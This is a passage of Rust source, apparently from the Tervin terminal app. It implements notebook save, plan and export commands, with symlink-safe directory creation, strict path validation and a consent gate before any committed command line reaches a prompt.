/// discovery admitted, the view is discovery's and names no text.
#[allow(
    clippy::too_many_arguments,
    reason = "every argument is one field of the answer, and grouping them into a struct \
              would put a type between the two callers and the thing they are building"
)]
fn view_of_notebook(
    store: &block_engine::Store,
    root: &Path,
    path: &str,
    entry: &block_engine::Found,
    consent: crate::state::Consent,
    digest: String,
    runs_dropped: usize,
) -> Result<NotebookView> {
    let text = read_inside_after(&entry.path, &|dir| inside_tervin(root, dir), || {}).ok();
    let parsed = text.as_deref().map(block_engine::notebook::parse);
    let notebook = match (&parsed, &entry.document) {
        (Some(parsed), _) => parsed,
        (None, block_engine::Document::Notebook(discovered)) => discovered,
        (None, _) => {
            return Err(CommandError::new(
                "no_such_notebook",
                format!("{path} is in .tervin/notebooks/ and is not a notebook."),
            ))
        }
    };
    let mut index = 0;
    let segments = notebook
        .segments
        .iter()
        .map(|segment| match segment {
            block_engine::notebook::Segment::Prose { text } => {
                NotebookSegmentView::Prose { text: text.clone() }
            }
            block_engine::notebook::Segment::Cell(cell) => {
                let at = index;
                index += 1;
                NotebookSegmentView::Cell(NotebookCellView {
                    index: at,
                    info: cell.info.clone(),
                    command: cell.command.clone(),
                    runs: cell.runs.clone(),
                    evidence: cell
                        .runs
                        .iter()
                        .map(|run| resolve_run(store, run))
                        .collect(),
                })
            }
        })
        .collect();

    Ok(NotebookView {
        path: path.to_string(),
        title: notebook.title(),
        segments,
        problems: notebook.problems.clone(),
        bytes: text.as_ref().map_or(entry.bytes, |text| text.len() as u64),
        text,
        consent,
        digest,
        runs_dropped,
    })
}

/// Look one run reference up in the history store.
fn resolve_run(store: &block_engine::Store, run: &block_engine::notebook::RunRef) -> RunEvidence {
    let id = tervin_core::BlockId::from_external(run.block_id.clone());
    // A store that cannot be read is the same answer as a Block that is not in it: the
    // reference is what the file says and nothing here confirms it. Reporting a database
    // error as a missing Block loses nothing, because neither one can show output.
    let found = store.get_block(&id).ok().flatten();
    let Some(block) = found else {
        return RunEvidence::Unresolved {
            block_id: run.block_id.clone(),
            command: run.command.clone(),
            status: run.status.clone(),
            exit_code: run.exit_code,
            at: run.at.clone(),
        };
    };

    let text = block_engine::parse::strip_ansi(&block.output.inline_text());
    let preview: String = text.chars().take(RUN_PREVIEW_CHARS).collect();
    let preview_truncated = preview.len() < text.len() || block.output.is_spilled();
    RunEvidence::Block {
        block_id: block.id.as_str().to_string(),
        command: block.command.clone(),
        status: block.status,
        exit_code: block.exit_code,
        started_at: block.started_at.to_rfc3339(),
        duration_ms: block.duration_ms,
        preview,
        output_bytes: block.output.total_bytes,
        preview_truncated,
    }
}

/// Write a notebook back to its file.
///
/// The one route in this module that alters `.tervin/`, and it exists because a notebook
/// is authored as well as read: the alternative is a panel that can show a document and
/// never write one, which is a viewer. `block-engine` still cannot write — discovery and
/// the parser are read-only by construction, and their audit test fails the build if that
/// changes — so the write is here, where the path rule is next to it.
///
/// Nothing writes on its own. A run does not touch the file: what running a cell produces
/// is a reference the panel holds until somebody saves, because a product that edited a
/// committed file behind its author would turn a reviewable artefact into one with two
/// authors.
#[tauri::command]
pub async fn notebook_save(
    state: State<'_, Arc<AppState>>,
    path: String,
    document: block_engine::Notebook,
    expected: Option<String>,
) -> Result<NotebookView> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || save_notebook(&store, &root, &path, document, expected.as_deref())).await
}

/// [`notebook_save`] without the Tauri wrapper, so a test drives real files.
///
/// `expected` is the file as the panel last read or wrote it, [`NotebookView::text`], and
/// a file that no longer holds it is refused as `changed_on_disk` rather than replaced
/// (#246). Absent for a notebook the panel has never read, which is a new one, and then
/// only creates: a name that is taken is refused as `already_exists` (#673).
fn save_notebook(
    store: &block_engine::Store,
    root: &Path,
    path: &str,
    mut document: block_engine::Notebook,
    expected: Option<&str>,
) -> Result<NotebookView> {
    let target = notebook_file(root, path)?;

    let cells = document.cell_count();
    if cells > block_engine::notebook::MAX_CELLS {
        return Err(CommandError::new(
            "too_many_cells",
            format!(
                "This notebook has {cells} command cells and Tervin keeps at most {}. \
                 Nothing was written; split it into two notebooks to keep every command.",
                block_engine::notebook::MAX_CELLS
            ),
        ));
    }
    let runs_dropped = document.bound_runs();

    let text = block_engine::notebook::render(&document);
    if text.len() as u64 > block_engine::workspace_dir::MAX_MEMBER_BYTES {
        // The same cap discovery reads with, on purpose: a file written past it would be
        // saved and then listed as too large to open, which is a state nothing could get
        // out of from inside Tervin.
        return Err(CommandError::new(
            "notebook_too_large",
            format!(
                "This notebook is {} bytes and Tervin reads at most {} from .tervin/. \
                 Nothing was written, because a file saved past that limit could not be \
                 opened again.",
                text.len(),
                block_engine::workspace_dir::MAX_MEMBER_BYTES
            ),
        ));
    }

    let target = tervin_directory_inside(root, &target, path, NOTEBOOK_SAVE)?;
    write_beside(
        &target,
        &text,
        expected.map_or(Expected::Absent, |text| Expected::Text(text.as_bytes())),
        &|dir, _| inside_tervin(root, dir),
    )
    .map_err(|e| match e.code.as_str() {
        // Their own codes, so the panel can say the file changed rather than that it failed.
        "changed_on_disk" | "already_exists" => e,
        _ => CommandError::new(
            "notebook_not_written",
            format!("{} could not be written: {}", target.display(), e.message),
        ),
    })?;

    // Read back rather than answered from what was sent. The file is the document, and a
    // panel that carried on showing what it handed over would be showing a notebook that
    // differs from the one in the repository — including in the case that matters, where
    // saving changed the directory's fingerprint and consent is now stale.
    let found = block_engine::workspace_dir::discover(root);
    let consent = crate::state::read_consent(store, root, &found.digest);
    let entry = notebook_in(&found, path)?;
    let block_engine::Document::Notebook(_) = &entry.document else {
        return Err(CommandError::new(
            "no_such_notebook",
            format!("{path} is in .tervin/notebooks/ and is not a notebook."),
        ));
    };
    view_of_notebook(
        store,
        root,
        path,
        entry,
        consent,
        found.digest.clone(),
        runs_dropped,
    )
}

/// Whose save a walk under `.tervin/` is making a directory for: the code its refusals
/// carry, which is the one the caller answers with, and the noun they name.
#[derive(Clone, Copy)]
pub(crate) struct Saving {
    code: &'static str,
    what: &'static str,
}

/// A notebook under `.tervin/notebooks/`, saved by [`notebook_save`].
pub(crate) const NOTEBOOK_SAVE: Saving = Saving {
    code: "notebook_not_written",
    what: "a notebook",
};

/// A Spec's file under `.tervin/specs/`, saved by `crate::work::save_spec_text`, whose
/// other refusals to write already carry `write_failed`.
pub(crate) const SPEC_SAVE: Saving = Saving {
    code: "write_failed",
    what: "a Spec",
};

/// A project's notes file, or a skill made from a note, written by `crate::knowledge`.
pub(crate) const KNOWLEDGE_SAVE: Saving = Saving {
    code: "knowledge_not_written",
    what: "a note",
};

/// Make the directory `target` goes in, under the project's `.tervin/`, refusing a link
/// anywhere between the project and it.
///
/// The callers check a handle as text ([`notebook_file`], and `crate::work::spec_file`
/// for a Spec), and a committed symlink makes text the wrong question: `.tervin`, the
/// directory below it, or the file itself can each be a link out of the project, and a
/// `mkdir` and a write by path both follow one. Looking first does not settle it either,
/// because a directory that was real when it was looked at can be a link by the time
/// something is made below it, and an empty directory outside the project is still
/// something Tervin put there.
///
/// So no directory is made by path. The walk starts at the project root, which is the
/// one name the repository does not control, and takes one name at a time: `mkdirat`
/// in the directory it holds, then `openat` on that name refusing a link, so what it
/// holds next is a real child of what it held before, whatever the names are swapped
/// for meanwhile. `.tervin` is asked where it is once it is held. A directory that is a
/// link is refused even when it leads somewhere inside `.tervin/`, which is the
/// reader's rule: discovery and the Spec listing do not follow one, so a file saved
/// through it would never be listed again. The file itself must not be a link either,
/// for the same reason.
///
/// What comes back is `target` in the directory the walk ended holding, by the kernel's
/// name for it, and [`replace_beside`] asks its caller again about the directory it opens
/// there: [`inside_tervin`] for a notebook, [`is_directory_below`] for a Spec. Before
/// that, the walk asks where every directory it holds is, and not only the last: `.tervin` can be renamed out of the project while it is held,
/// everything made below it then goes with it, and the last can be moved back in alone.
/// Each is asked separately, one after another, so that is a sample per directory and
/// not one moment: an ancestor found inside can be moved out for good before the next is
/// asked, and a success does not show that every directory held was inside at once, nor
/// that none the walk made, `.tervin` included, was left outside without being named.
/// A directory the walk makes is opened only if it is still the one `fstatat` found
/// there, so the walk never goes on through one put at that name in the meantime, and
/// one whose identity `fstatat` cannot read is not opened at all: the walk is refused
/// there, and that directory is accounted for like any other.
///
/// Each directory the walk makes, `.tervin` itself included, is recorded the moment
/// `mkdirat` succeeds, with the device and inode `fstatat` finds at that name straight
/// after. When the walk ends outside `.tervin/`, or is refused anywhere after the
/// project is opened, the file being a link included, those are removed deepest first,
/// by name in the directory each was made in, only while empty, and only when the name
/// still has the recorded identity; the save is refused naming each one, at the name
/// it now has in the directory it was made in, left behind and why.
/// That leaves three ways a directory this made can remain that are each reported as
/// left: the removal fails, the name now holds something else (the directory was
/// renamed away, and is not looked for), or its identity could not be read. And two it
/// cannot see. The check and the `unlinkat` are two calls with no remove-by-inode
/// between them, so a directory swapped in between them is removed instead, and a swap
/// between `mkdirat` and its `fstatat` records the substitute's identity, which is then
/// the one opened, checked and removed. `AT_REMOVEDIR` means that can only ever be an
/// empty directory, one per removal attempted, and the directory made survives wherever
/// it was moved. So a removal is reported as the empty directory removed at a name,
/// with the directory made there possibly elsewhere, and never as proof that it is gone.
fn tervin_directory_inside(
    root: &Path,
    target: &Path,
    handle: &str,
    saving: Saving,
) -> Result<PathBuf> {
    tervin_directory_inside_after(root, target, handle, saving, |_| {})
}

/// [`tervin_directory_inside`], with `interference` run at each [`WalkMoment`], where
/// another process could act.
#[cfg(any(target_os = "macos", target_os = "linux"))]
pub(crate) fn tervin_directory_inside_after(
    root: &Path,
    target: &Path,
    handle: &str,
    saving: Saving,
    mut interference: impl FnMut(WalkMoment),
) -> Result<PathBuf> {
    use std::os::fd::AsRawFd;
    use std::os::unix::ffi::OsStrExt;

    let refuse = |what: String| {
        CommandError::new(
            saving.code,
            format!(
                "{what}, which {} may not be. Nothing was written.",
                saving.what
            ),
        )
    };
    let not_created = |at: &Path, e: std::io::Error| {
        CommandError::new(
            saving.code,
            format!("{} could not be created: {e}", at.display()),
        )
    };
    let c_string = |name: &std::ffi::OsStr, at: &Path| {
        std::ffi::CString::new(name.as_bytes()).map_err(|e| not_created(at, e.into()))
    };
    // The mode `create_dir_all` asks for, so the umask decides as it did before.
    const MODE: libc::mode_t = 0o777;
    // Make `name` in `held`; whether this call is what made it.
    let make = |held: &std::os::fd::OwnedFd, name_c: &std::ffi::CStr, at: &Path| {
        // SAFETY: `held` is open and `name_c` is a NUL-terminated string that outlives
        // the call.
        match retrying(|| unsafe { libc::mkdirat(held.as_raw_fd(), name_c.as_ptr(), MODE) }) {
            Ok(_) => Ok(true),
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => Ok(false),
            Err(e) => Err(not_created(at, e)),
        }
    };
    let open = |held: &std::os::fd::OwnedFd, name_c: &std::ffi::CStr, at: &Path| {
        open_directory(Some(held), name_c).map_err(|e| {
            refuse(format!(
                "{} is a symbolic link or is not a directory ({e})",
                at.display()
            ))
        })
    };
    // What is at `name` in `dir` now, by device and inode, without following a link.
    let identity = |dir: &std::os::fd::OwnedFd,
                    name_c: &std::ffi::CStr|
     -> std::io::Result<(libc::dev_t, libc::ino_t)> {
        let mut stat = std::mem::MaybeUninit::<libc::stat>::uninit();
        // SAFETY: `dir` is open, `name_c` is a NUL-terminated string that outlives the
        // call, and `stat` is room for the one `stat` the call writes.
        retrying(|| unsafe {
            libc::fstatat(
                dir.as_raw_fd(),
                name_c.as_ptr(),
                stat.as_mut_ptr(),
                libc::AT_SYMLINK_NOFOLLOW,
            )
        })?;
        // SAFETY: the call succeeded, so it filled `stat`.
        let stat = unsafe { stat.assume_init() };
        Ok((stat.st_dev, stat.st_ino))
    };

    let outside = || refuse(format!("{handle} is not under the project's .tervin/"));
    let below_root = target
        .parent()
        .and_then(|parent| parent.strip_prefix(root).ok())
        .ok_or_else(outside)?;

    // Resolved, so that a project opened through a link is still opened, and the last
    // name is then one `open_directory` has no link to refuse at.
    let start = root.canonicalize().map_err(|e| not_created(root, e))?;
    let held = open_directory(None, &c_string(start.as_os_str(), root)?)
        .map_err(|e| not_created(root, e))?;

    // Every directory held, the project first, so each one made can be undone in the
    // directory it was made in without a path. Nothing is made before this line, and
    // every way out after it goes through the accounting below.
    let mut chain = vec![held];
    // Every directory the walk made, `.tervin` included, recorded the moment `mkdirat`
    // answers and before anything else can fail: the index in `chain` of the directory
    // it was made in, its name there, the path it was asked for by, and what was at that
    // name right after.
    let mut made: Vec<(usize, std::ffi::CString, PathBuf, std::io::Result<_>)> = Vec::new();
    let mut at = root.to_path_buf();
    let walked = (|| -> Result<()> {
        for name in below_root {
            at.push(name);
            let name_c = c_string(name, &at)?;
            let parent = chain.len() - 1;
            let mut made_as = None;
            if make(&chain[parent], &name_c, &at)? {
                interference(WalkMoment::Unrecorded);
                let id = identity(&chain[parent], &name_c);
                made_as = id.as_ref().ok().copied();
                let unread = id.as_ref().err().map(ToString::to_string);
                made.push((parent, name_c.clone(), at.clone(), id));
                // With nothing to compare what is opened against, the walk cannot show it
                // goes on through what it made, so it stops here, with the record kept.
                if let Some(e) = unread {
                    return Err(CommandError::new(
                        saving.code,
                        format!(
                            "{} could not be identified after Tervin made it ({e}). Nothing \
                             was written.",
                            at.display()
                        ),
                    ));
                }
                interference(WalkMoment::Made);
            }
            let next = open(&chain[parent], &name_c, &at)?;
            // What was opened is what was made, or the walk would go on through a directory
            // put at that name while Tervin's went wherever it was moved.
            if made_as.is_some_and(|made_as| identity(&next, c".").ok() != Some(made_as)) {
                return Err(CommandError::new(
                    saving.code,
                    format!(
                        "{} was replaced after Tervin made it. Nothing was written.",
                        at.display()
                    ),
                ));
            }
            chain.push(next);
            // `.tervin`, asked where it is before anything is made below it.
            if parent == 0 {
                let real = held_directory_path(&chain[1]);
                if !real.is_ok_and(|real| inside_tervin(root, &real)) {
                    return Err(refuse(format!(
                        "{} is not a directory inside the project",
                        at.display()
                    )));
                }
                interference(WalkMoment::TervinHeld);
            }
        }
        Ok(())
    })();

    interference(WalkMoment::Ended);

    // `.tervin` was inside when it was asked, and can have been renamed away since; the
    // directories made after that are then outside. So every directory held below the
    // project is asked again, and not only the last: one moved out takes what was made in
    // it along, and the last can be moved back in on its own. A walk that failed is undone
    // too, wherever it is, because a refused save keeps nothing it made. Each is asked on
    // its own, so one found inside can move out for good before the next is asked, and
    // the walk still succeeds: SECURITY.md says so rather than this sampling more.
    let mut away = None;
    let mut ended = None;
    let mut asked = root.to_path_buf();
    for (dir, name) in chain[1..].iter().zip(below_root) {
        asked.push(name);
        match held_directory_path(dir) {
            Ok(real) if inside_tervin(root, &real) => {
                ended = Some(real);
                interference(WalkMoment::Sampled);
            }
            place => {
                away = Some((asked, place));
                break;
            }
        }
    }
    let why = match away {
        Some((asked, Err(e))) => format!("{} could not be found again ({e})", asked.display()),
        Some((asked, Ok(real))) => format!(
            "{} is now {}, outside the project's .tervin/",
            asked.display(),
            real.display()
        ),
        None => {
            let refused = match (walked, ended) {
                (Err(e), _) => e,
                (Ok(()), Some(real)) => {
                    let resolved = real.join(target.file_name().unwrap_or_default());
                    let link = std::fs::symlink_metadata(&resolved)
                        .is_ok_and(|m| m.file_type().is_symlink());
                    if !link {
                        return Ok(resolved);
                    }
                    refuse(format!("{handle} is a symbolic link"))
                }
                // A walk that held nothing below the project ended nowhere under `.tervin`.
                (Ok(()), None) => outside(),
            };
            // Nothing was made and nothing moved, so the refusal is the whole account.
            if made.is_empty() {
                return Err(refused);
            }
            refused
                .message
                .trim_end_matches(" Nothing was written.")
                .trim_end_matches('.')
                .to_string()
        }
    };

    // Removed by name, so each is first checked to still be the directory that was made,
    // and one that is not is left alone. A swap between that check and `unlinkat`, or
    // between `mkdirat` and the `fstatat` that recorded it, is not closed, because there
    // is no call that removes by inode; `AT_REMOVEDIR` removes only an empty directory, so
    // what such a swap can cost is one empty directory per removal attempted. It is also
    // why a removal is reported as the name it emptied and not as the directory made.
    let mut removed = Vec::new();
    let mut unremoved = Vec::new();
    for (parent, name_c, asked, made_as) in made.iter().rev() {
        let parent = &chain[*parent];
        // Named where the directory it was made in is now, which is where the name is
        // checked and removed: `.tervin`, or any directory above this one, can have moved.
        let path = held_directory_path(parent).map_or_else(
            |_| asked.clone(),
            |dir| dir.join(std::ffi::OsStr::from_bytes(name_c.to_bytes())),
        );
        let result = match made_as {
            Err(e) => Err(format!("it could not be identified when it was made: {e}")),
            Ok(made_as) => match identity(parent, name_c) {
                Err(e) => Err(format!("it could not be identified again: {e}")),
                Ok(now) if now != *made_as => Err(
                    "that name now holds something Tervin did not make, which was left \
                     alone; the directory Tervin made there may still exist elsewhere"
                        .to_string(),
                ),
                Ok(_) => {
                    interference(WalkMoment::Removing);
                    // SAFETY: `parent` is open and `name_c` is a NUL-terminated string
                    // that outlives the call.
                    retrying(|| unsafe {
                        libc::unlinkat(parent.as_raw_fd(), name_c.as_ptr(), libc::AT_REMOVEDIR)
                    })
                    .map(drop)
                    .map_err(|e| e.to_string())
                }
            },
        };
        match result {
            Ok(()) => removed.push(path.display().to_string()),
            Err(why) => unremoved.push(format!("{} ({why})", path.display())),
        }
    }
    let mut left = Vec::new();
    if !unremoved.is_empty() {
        left.push(format!(
            "Tervin left these directories it had made, which may still exist: {}",
            unremoved.join("; ")
        ));
    }
    if !removed.is_empty() {
        left.push(format!(
            "Tervin removed the empty directory at {}, each after finding there the device \
             and inode it read just after making one; another empty directory swapped in at \
             that name before that read, or before the removal, is removed in its place, so \
             the directory Tervin made there may still exist elsewhere",
            removed.join(", ")
        ));
    }
    if left.is_empty() {
        left.push("Tervin had made no directories".to_string());
    }
    Err(CommandError::new(
        saving.code,
        format!("{why}. {}. Nothing was written.", left.join(". ")),
    ))
}

/// The moments in [`tervin_directory_inside_after`] at which a test acts as another
/// process would.
pub(crate) enum WalkMoment {
    /// `.tervin` is held and was found inside the project, and nothing is made below it.
    TervinHeld,
    /// `mkdirat` has just made a directory, and nothing has looked at its name yet.
    Unrecorded,
    /// The walk has just made a directory and recorded what is at its name, and not
    /// opened it.
    Made,
    /// The walk has stopped, finished or not, and has not asked where it ended.
    Ended,
    /// The final check has found one held directory inside `.tervin/`, and has not asked
    /// about the next.
    Sampled,
    /// The cleanup has found at a name the identity it recorded there, and has not
    /// removed it.
    Removing,
}

#[cfg(not(any(target_os = "macos", target_os = "linux")))]
pub(crate) fn tervin_directory_inside_after(
    _root: &Path,
    target: &Path,
    _handle: &str,
    _saving: Saving,
    _interference: impl FnMut(WalkMoment),
) -> Result<PathBuf> {
    Err(confined_writes_unbuilt(target))
}

/// Whether a resolved `path` is inside this project's `.tervin/`, and `.tervin/` inside
/// the project.
///
/// Both halves, because `.tervin` can itself be a link: resolved, it is then wherever
/// the link says, and only the project root is a name the repository does not control.
/// A path that cannot be resolved is not shown to be inside, so it is not.
fn inside_tervin(root: &Path, path: &Path) -> bool {
    let dir = root.join(block_engine::workspace_dir::DIR_NAME);
    match (dir.canonicalize(), root.canonicalize()) {
        (Ok(dir), Ok(root)) => path.starts_with(dir) && path.starts_with(root),
        _ => false,
    }
}

/// Whether `held`, the `fstat` of the directory a save holds, is the directory `names` reach
/// below the project root, by device and inode.
///
/// By identity and not by spelling, because the kernel names a directory as it is spelled
/// on disk and a case-insensitive volume, macOS's default, opens a committed
/// `.tervin/Specs` for `.tervin/specs`: comparing the two names refused the one save meant
/// for that directory (T034's code review, item 2). The fixed directory is reached from the
/// resolved root one name at a time, each opened refusing a link, so the root is still the
/// one name the repository does not control and a link below it, `.tervin` swapped for one
/// included, still reaches nothing. The held side is the descriptor's own `fstat` and not a
/// name: a name the kernel gave a moment before can reach another directory by the time it
/// is read, through a link put at one of its ancestors meanwhile, and asked about by name the
/// decoy matched itself (pane-and-file-writes review round 3, finding 2). Each call walks the
/// fixed names again, so it answers where the held directory is at that moment: a sample, as
/// before, of a directory that is now the one written to.
#[cfg(any(target_os = "macos", target_os = "linux"))]
pub(crate) fn is_directory_below(root: &Path, names: &[&str], held: &std::fs::Metadata) -> bool {
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::fs::MetadataExt;

    let fixed = (|| {
        let root = root.canonicalize().ok()?;
        let root_c = std::ffi::CString::new(root.as_os_str().as_bytes()).ok()?;
        let mut dir = open_directory(None, &root_c).ok()?;
        for name in names {
            dir = open_directory(Some(&dir), &std::ffi::CString::new(*name).ok()?).ok()?;
        }
        std::fs::File::from(dir).metadata().ok()
    })();
    fixed.is_some_and(|fixed| {
        held.is_dir() && (held.dev(), held.ino()) == (fixed.dev(), fixed.ino())
    })
}

/// Nowhere to hold a directory, so nothing is shown to be the one asked for.
#[cfg(not(any(target_os = "macos", target_os = "linux")))]
pub(crate) fn is_directory_below(_root: &Path, _names: &[&str], _held: &std::fs::Metadata) -> bool {
    false
}

/// The file a notebook handle names, checked component by component.
///
/// The handle is the one discovery produces — `notebooks/onboarding.md` — and this is the
/// one place a path from the UI becomes a file `.tervin/` does not already contain, since
/// a notebook being saved for the first time is not in any listing to be matched against.
/// So the rule is syntactic and strict rather than a lookup: the first component must be
/// `notebooks`, every component must be letters, digits, `.`, `-` or `_` and must not
/// begin with a dot, and the last must end in `.md`. `..` is not a case to catch — it
/// begins with a dot, and no component can contain a separator to escape with.
fn notebook_file(root: &Path, handle: &str) -> Result<PathBuf> {
    /// How deep under `.tervin/` a notebook may sit.
    ///
    /// `notebooks/` plus three, matching what discovery walks: a file written deeper than
    /// discovery looks would be saved and never listed again.
    const MAX_COMPONENTS: usize = 4;

    let refuse = |detail: &str| {
        Err(CommandError::new(
            "bad_notebook_path",
            format!(
                "{handle:?} is not a notebook path. {detail} A notebook lives at \
                 .tervin/notebooks/<name>.md: letters, digits, dots, dashes and \
                 underscores."
            ),
        ))
    };

    let parts: Vec<&str> = handle.split('/').collect();
    if parts.first() != Some(&block_engine::Member::Notebook.location()) {
        return refuse("It does not start with notebooks/.");
    }
    if parts.len() < 2 || parts.len() > MAX_COMPONENTS {
        return refuse("It names no file, or one deeper than Tervin looks.");
    }
    for part in &parts {
        if part.is_empty() || part.starts_with('.') {
            return refuse("One part of it is empty or begins with a dot.");
        }
        if !part
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-' || c == '_')
        {
            return refuse("One part of it has a character a file name may not have.");
        }
    }
    let Some(name) = parts.last() else {
        return refuse("It names no file.");
    };
    if !name.to_ascii_lowercase().ends_with(".md") || name.len() <= 3 {
        return refuse("The file it names is not a .md document.");
    }

    Ok(root
        .join(block_engine::workspace_dir::DIR_NAME)
        .join(handle))
}

/// The line running one cell would submit.
///
/// The gate on a notebook, and the same gate a workflow has: it refuses unless an answer
/// is on record for this `.tervin/` *as it is now*, so a notebook that arrived with a
/// clone — or one that changed under a pull, or one saved a moment ago — is read by
/// somebody before a cell of it reaches a prompt.
///
/// The command comes from the file rather than from the caller, which is the other half
/// of what this is for: a panel that had a document on screen while the file changed
/// underneath it would otherwise run the text it was showing.
///
/// Nothing here runs. The line goes back to the caller, which shows it, and it then goes
/// through Tervin Rules on its way to the pane like anything else that runs.
#[tauri::command]
pub async fn notebook_plan(
    state: State<'_, Arc<AppState>>,
    path: String,
    cell: usize,
) -> Result<NotebookPlan> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || plan_notebook_cell(&store, &root, &path, cell)).await
}

/// [`notebook_plan`] without the Tauri wrapper, so tests drive real files and a real
/// database rather than an `AppState`.
fn plan_notebook_cell(
    store: &block_engine::Store,
    root: &Path,
    path: &str,
    cell: usize,
) -> Result<NotebookPlan> {
    let found = block_engine::workspace_dir::discover(root);
    match crate::state::read_consent(store, root, &found.digest) {
        crate::state::Consent::Given { .. } => {}
        crate::state::Consent::Stale { .. } => {
            return Err(CommandError::new(
                "workspace_not_enabled",
                "This project's .tervin/ has changed since it was enabled, so the answer \
                 given then does not cover these commands. Open “Project directory” in \
                 the command palette to read what is there now.",
            ));
        }
        crate::state::Consent::Unasked => {
            return Err(CommandError::new(
                "workspace_not_enabled",
                "This project's .tervin/ is not enabled. Open “Project directory” in the \
                 command palette to read the command lines it holds, and enable them there.",
            ));
        }
    }

    let entry = notebook_in(&found, path)?;
    let block_engine::Document::Notebook(notebook) = &entry.document else {
        return Err(CommandError::new(
            "no_such_notebook",
            format!("{path} is in .tervin/notebooks/ and is not a notebook."),
        ));
    };
    let Some(found_cell) = notebook.cell(cell) else {
        return Err(CommandError::new(
            "no_such_cell",
            format!(
                "{path} has {} command cells, so there is no cell {}. It has been edited \
                 since this was on screen.",
                notebook.cell_count(),
                cell + 1
            ),
        ));
    };

    Ok(NotebookPlan {
        path: path.to_string(),
        cell,
        name: notebook.title().unwrap_or_else(|| entry.name.clone()),
        command: found_cell.command.clone(),
        digest: found.digest,
    })
}

// ============================================================ export
//
// Spec 06.5 in one sentence: a workflow or notebook exports as a *file*, and there is no
// service to send it to. Tervin refuses the hosted half permanently — it needs accounts,
// seats and somewhere to hold other people's commands — so a control that produced a
// path and called it sharing would be the fake feature parity DESIGN.md lists as an
// instant reject. What these two commands do is write a file where the user pointed, and
// answer with where it went. Nothing leaves the machine.
//
// Neither is gated on `.tervin/` consent, and the line is the one `notebook_open` draws:
// reading a document is reading. Consent gates the routes that put a committed command
// line at a prompt — `workflow_plan` and `notebook_plan` — and copying a file the user
// can already open is not one of them.

/// Where an exported document went, and what went into it.
///
/// The path is answered rather than composed by the caller, for the reason
/// [`theme_export`] answers with one: a `~/` is expanded on this side, and a sentence
/// naming a path the writer did not use is a sentence that is wrong somewhere.
#[derive(Debug, Serialize)]
pub struct Export {
    pub path: String,
    pub bytes: usize,
    /// Recorded runs whose output is in the file. Zero for a workflow, which records
    /// none, and zero for a notebook exported without output.
    pub runs_written: usize,
    /// Recorded runs whose output is *not* in the file — this machine does not hold the
    /// Block, or holds it and could not read what it printed. The file says which of the
    /// two for each one; this count is here so the surface can say how many without
    /// reading back what it just wrote.
    pub runs_unresolved: usize,
}

/// How much of one run's output an export carries, in characters.
///
/// A Block's output is bounded by the history store and by nothing a document wants: a
/// `cargo build` that printed forty megabytes is one Block, and a markdown file nobody
/// can open is not an export. 64 K characters is around a thousand full-width terminal
/// lines — past any output that belongs in something a person reads — and what was cut
/// is said in the file, beside the Block id that still holds all of it. A notebook at
/// every cap ([`block_engine::notebook::MAX_CELLS`] cells holding
/// [`block_engine::notebook::MAX_RUNS_PER_CELL`] runs each) is the worst case, which
/// makes the size of an export bounded rather than whatever a shell happened to print.
const MAX_EXPORT_RUN_OUTPUT: usize = 64 * 1024;

/// What the export says about itself, inside the file, above the output it put there.
///
/// Written into the document and not only shown in the interface: this file outlives the
/// window that made it, and whoever opens it next has no way to know that the notebook in
/// `.tervin/` carries none of this.
const OUTPUT_DISCLOSURE: &str = "Tervin wrote this section when the file was exported. It \
is not part of the notebook in .tervin/: the committed document records a reference to \
each run (the Block's id, its exit code and the time) and never what the run printed, \
because command output routinely carries a token, an internal hostname or somebody's home \
directory. This file carries it, so this file is not the committed one.";

/// Write a workflow to a file the user named, and answer with where it went.
///
/// The bytes are the committed file's, copied rather than re-serialised. Re-serialising
/// would need a YAML writer here and would silently drop the comments and the key order
/// the author wrote, so what lands on disk would be a document Tervin composed out of a
/// document somebody else wrote. A workflow travels the way the repository does; this is
/// the same file, somewhere else.
#[tauri::command]
pub async fn workflow_export(
    state: State<'_, Arc<AppState>>,
    path: String,
    destination: String,
) -> Result<Export> {
    let root = state.project_root();
    blocking(move || export_workflow(&root, &path, &destination)).await
}

/// [`workflow_export`] without the Tauri wrapper, so a test drives real files.
fn export_workflow(root: &Path, path: &str, destination: &str) -> Result<Export> {
    let found = block_engine::workspace_dir::discover(root);
    let entry = workflow_in(&found, path)?;
    // The file discovery already read, at the path discovery produced. Nothing from the
    // webview is joined onto anything here.
    let text = std::fs::read(&entry.path).map_err(|e| {
        CommandError::new(
            "workflow_unreadable",
            format!("{} could not be read: {e}", entry.path.display()),
        )
    })?;
    let (written, bytes) = write_export(destination, &text)?;
    Ok(Export {
        path: written.display().to_string(),
        bytes,
        runs_written: 0,
        runs_unresolved: 0,
    })
}

/// Write a notebook to a file the user named, optionally with what its runs printed.
///
/// This is the one place in the product where command output is written into a document.
/// The committed notebook never holds any — `notebook_save` writes a reference and
/// nothing else, because `.tervin/` is committed and output routinely carries a token, an
/// internal hostname or a home directory. An export is a file the user asked for, at a
/// path they chose, so the answer here is different; what does not change is that they
/// are told, in the interface before it is written and in the file afterwards.
///
/// Off unless asked for. A default that carried output would make the safe case the one
/// nobody selects.
#[tauri::command]
pub async fn notebook_export(
    state: State<'_, Arc<AppState>>,
    path: String,
    destination: String,
    include_output: bool,
) -> Result<Export> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || export_notebook(&store, &root, &path, &destination, include_output)).await
}

/// [`notebook_export`] without the Tauri wrapper, so a test drives real files and a real
/// database rather than an `AppState`.
fn export_notebook(
    store: &block_engine::Store,
    root: &Path,
    path: &str,
    destination: &str,
    include_output: bool,
) -> Result<Export> {
    let found = block_engine::workspace_dir::discover(root);
    let entry = notebook_in(&found, path)?;
    let block_engine::Document::Notebook(notebook) = &entry.document else {
        return Err(CommandError::new(
            "no_such_notebook",
            format!("{path} is in .tervin/notebooks/ and is not a notebook."),
        ));
    };

    // The file's own bytes, so an export without output is the committed document
    // character for character rather than a re-render of it. `notebook::render` is the
    // inverse of the parser for everything a person writes, but "inverse for everything
    // a person writes" is not "identical", and an export is not the place to find out.
    let mut text = std::fs::read_to_string(&entry.path).map_err(|e| {
        CommandError::new(
            "notebook_unreadable",
            format!("{} could not be read: {e}", entry.path.display()),
        )
    })?;

    let mut written = 0;
    let mut unresolved = 0;
    if include_output {
        let (section, resolved, missing) = runs_section(store, notebook);
        written = resolved;
        unresolved = missing;
        if !text.ends_with('\n') {
